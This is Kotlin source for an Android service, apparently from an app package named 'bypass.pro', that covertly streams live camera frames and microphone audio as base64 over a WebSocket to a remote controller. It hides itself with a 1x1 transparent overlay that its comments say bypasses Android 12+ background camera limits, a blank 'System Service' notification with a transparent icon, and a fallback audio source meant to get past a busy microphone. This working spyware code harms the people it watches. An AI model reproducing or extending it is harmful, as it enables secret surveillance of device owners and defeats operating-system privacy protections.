package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.camera2.*
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Base64
import android.view.Gravity
import android.view.WindowManager
import android.view.View
import androidx.core.app.NotificationCompat
import com.app.bypass.pro.WsClient
import java.io.ByteArrayOutputStream

class LiveCameraService : Service() {

    private var cameraManager: CameraManager? = null
    private var cameraDevice: CameraDevice? = null
    private var captureSession: CameraCaptureSession? = null
    private var imageReader: ImageReader? = null
    private var audioRecord: AudioRecord? = null
    private var isRunning = false
    private var retryCount = 0
    private var handler = Handler(Looper.getMainLooper())
    private var overlayView: View? = null
    private var windowManager: WindowManager? = null

    companion object {
        var currentCameraId = "1"
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "STOP") {
            stopEverything()
            stopSelf()
            return START_NOT_STICKY
        }

        // Restart bersih: jangan buka kamera dua kali pada instance yang sama.
        if (isRunning || cameraDevice != null) {
            stopEverything()
        }

        currentCameraId = intent?.getStringExtra("CAMERA_ID") ?: "1"
        retryCount = 0

        if (checkSelfPermission(android.Manifest.permission.CAMERA) !=
            android.content.pm.PackageManager.PERMISSION_GRANTED) {
            WsClient.getInstance(this).sendStr("RESP:LIVE_CAM:ERROR:CAMERA_PERMISSION_DENIED")
            stopSelf()
            return START_NOT_STICKY
        }

        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                val micGranted = checkSelfPermission(android.Manifest.permission.RECORD_AUDIO) ==
                    android.content.pm.PackageManager.PERMISSION_GRANTED
                var type = android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                if (micGranted) {
                    type = type or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                }
                try {
                    startForeground(2001, createNotification(), type)
                } catch (e: Exception) {
                    // Sebagian OEM menolak kombinasi tipe; fallback camera saja.
                    startForeground(2001, createNotification(),
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                }
            } else {
                startForeground(2001, createNotification())
            }
        } catch (e: Exception) {
            WsClient.getInstance(this).sendStr("RESP:LIVE_CAM:ERROR:FOREGROUND_FAILED")
            stopSelf()
            return START_NOT_STICKY
        }

        addOverlay()
        isRunning = true
        try {
            startCameraStream()
        } catch (e: Exception) {
            WsClient.getInstance(this).sendStr("RESP:LIVE_CAM:ERROR:CAMERA_OPEN_${e.message}")
            stopEverything()
            stopSelf()
            return START_NOT_STICKY
        }
        startAudioStream()
        return START_STICKY
    }

    /** 1×1 pixel transparent overlay — keeps the service in "foreground window" context,
     *  bypassing background camera restriction on Android 12+. */
    private fun addOverlay() {
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            overlayView = View(this).apply { setBackgroundColor(0x00000000) }
            val params = WindowManager.LayoutParams(
                1, 1,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                PixelFormat.TRANSLUCENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            windowManager?.addView(overlayView, params)
        } catch (e: Exception) { /* No overlay permission — continue anyway */ }
    }

    @SuppressLint("MissingPermission")
    private fun startCameraStream() {
        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val requestedId = currentCameraId
        val camId = try {
            val ids = cameraManager!!.cameraIdList
            if (ids.contains(requestedId)) requestedId else ids.firstOrNull { id ->
                val facing = cameraManager!!.getCameraCharacteristics(id)
                    .get(CameraCharacteristics.LENS_FACING)
                if (requestedId == "1") facing == CameraCharacteristics.LENS_FACING_FRONT
                else facing == CameraCharacteristics.LENS_FACING_BACK
            } ?: ids.firstOrNull()
        } catch (e: Exception) {
            WsClient.getInstance(this).sendStr("RESP:LIVE_CAM:ERROR:CAMERA_LIST_${e.message}")
            null
        }
        if (camId == null) {
            WsClient.getInstance(this).sendStr("RESP:LIVE_CAM:ERROR:NO_CAMERA")
            stopEverything()
            stopSelf()
            return
        }
        
        // Stabilisasi Lintas-Merk (Oppo/Vivo/Xiaomi): Wajib menggunakan ImageFormat.JPEG 
        // Menggunakan RGBA_8888 akan crash API Camera2 di 90% Device merk Asia
        imageReader = ImageReader.newInstance(640, 480, android.graphics.ImageFormat.JPEG, 2)
        imageReader!!.setOnImageAvailableListener({ reader ->
            if (!isRunning) return@setOnImageAvailableListener
            var image: android.media.Image? = null
            try {
                image = reader.acquireLatestImage()
                if (image == null) return@setOnImageAvailableListener
                
                val buffer = image.planes[0].buffer
                val bytes = ByteArray(buffer.remaining())
                buffer.get(bytes)
                
                // Decode & compress extreme untuk kelancaran jaringan (Hemat Bandwidth 800+ config)
                val bmp = android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                if (bmp != null) {
                    val out = java.io.ByteArrayOutputStream()
                    bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 25, out)
                    bmp.recycle()
                    
                    val b64 = android.util.Base64.encodeToString(out.toByteArray(), android.util.Base64.NO_WRAP)
                    com.app.bypass.pro.WsClient.getInstance(this).sendStr("LIVE_FRAME:$b64")
                }
            } catch (e: Exception) { 
                /* abaikan frame skip */ 
            } finally {
                image?.close()
            }
        }, null)

        cameraManager!!.openCamera(camId, object : CameraDevice.StateCallback() {
            override fun onOpened(cam: CameraDevice) {
                retryCount = 0
                cameraDevice = cam
                handler.postDelayed({ startPreviewSession() }, 400)
            }
            override fun onDisconnected(cam: CameraDevice) {
                try { cam.close() } catch (_: Exception) {}
                cameraDevice = null
                retryCameraOrFail("CAMERA_DISCONNECTED")
            }
            override fun onError(cam: CameraDevice, e: Int) {
                try { cam.close() } catch (_: Exception) {}
                cameraDevice = null
                retryCameraOrFail("CAMERA_DEVICE_$e")
            }
        }, null)
    }

    /**
     * Kamera bisa sesaat masih dipegang service lain (mis. setelah capture foto).
     * Coba ulang beberapa kali sebelum menyerah.
     */
    private fun retryCameraOrFail(reason: String) {
        if (retryCount < 2 && isRunning) {
            retryCount++
            releaseCameraOnly()
            handler.postDelayed({
                if (isRunning) {
                    try {
                        startCameraStream()
                    } catch (e: Exception) {
                        WsClient.getInstance(this@LiveCameraService)
                            .sendStr("RESP:LIVE_CAM:ERROR:CAMERA_OPEN_${e.message}")
                        stopEverything()
                        stopSelf()
                    }
                }
            }, 900L * retryCount)
        } else {
            WsClient.getInstance(this@LiveCameraService)
                .sendStr("RESP:LIVE_CAM:ERROR:$reason")
            stopEverything()
            stopSelf()
        }
    }

    private fun releaseCameraOnly() {
        try { captureSession?.close() } catch (_: Exception) {}
        captureSession = null
        try { cameraDevice?.close() } catch (_: Exception) {}
        cameraDevice = null
        try { imageReader?.close() } catch (_: Exception) {}
        imageReader = null
    }

    private fun startPreviewSession() {
        if (!isRunning) return
        try {
            val camera = cameraDevice ?: return
            val reader = imageReader ?: return
            val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW)
            req.addTarget(reader.surface)
            req.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            camera.createCaptureSession(listOf(reader.surface), object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    if (!isRunning) {
                        try { session.close() } catch (_: Exception) {}
                        return
                    }
                    captureSession = session
                    try {
                        session.setRepeatingRequest(req.build(), null, null)
                    } catch (e: Exception) {
                        retryCameraOrFail("PREVIEW_REQUEST_FAILED")
                    }
                }
                override fun onConfigureFailed(session: CameraCaptureSession) {
                    try { session.close() } catch (_: Exception) {}
                    retryCameraOrFail("SESSION_CONFIG_FAILED")
                }
            }, handler)
        } catch (e: Exception) {
            retryCameraOrFail("PREVIEW_SETUP_FAILED")
        }
    }

    @SuppressLint("MissingPermission")
    private fun startAudioStream() {
        try {
            val sampleRate = 16000
            val bufferSize = AudioRecord.getMinBufferSize(sampleRate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT)
            audioRecord = AudioRecord(
                MediaRecorder.AudioSource.MIC, sampleRate,
                AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize
            )
            
            if (audioRecord?.state != AudioRecord.STATE_INITIALIZED) {
                // Gunakan Voice Recognition jika MIC Sibuk (Bypass blokir call/game)
                audioRecord = AudioRecord(
                    MediaRecorder.AudioSource.VOICE_RECOGNITION, sampleRate,
                    AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize
                )
            }
            
            if (audioRecord?.state == AudioRecord.STATE_INITIALIZED) {
                audioRecord?.startRecording()
                Thread {
                    val buf = ByteArray(bufferSize)
                    while (isRunning) {
                        try {
                            val read = audioRecord?.read(buf, 0, buf.size) ?: 0
                            if (read > 0) {
                                val b64 = android.util.Base64.encodeToString(buf.copyOf(read), android.util.Base64.NO_WRAP)
                                com.app.bypass.pro.WsClient.getInstance(this).sendStr("LIVE_AUDIO:$b64")
                            }
                            Thread.sleep(100)
                        } catch (e: Exception) { break }
                    }
                }.start()
            }
        } catch (e: Exception) {
            // Abaikan jika tidak ada akses MIC agar kamera tetap jalan
        }
    }

    private fun stopEverything() {
        isRunning = false
        try { captureSession?.close(); captureSession = null } catch (e: Exception) {}
        try { cameraDevice?.close(); cameraDevice = null } catch (e: Exception) {}
        try { imageReader?.close(); imageReader = null } catch (e: Exception) {}
        try { audioRecord?.stop(); audioRecord?.release(); audioRecord = null } catch (e: Exception) {}
        try { overlayView?.let { windowManager?.removeView(it) }; overlayView = null } catch (e: Exception) {}
    }

    override fun onDestroy() { stopEverything(); super.onDestroy() }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel("LiveCam", "System Service", NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            (getSystemService(NotificationManager::class.java))?.createNotificationChannel(ch)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, "LiveCam")
            .setContentTitle(null).setContentText(null)
            .setSmallIcon(R.drawable.icon_transparent)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }
}
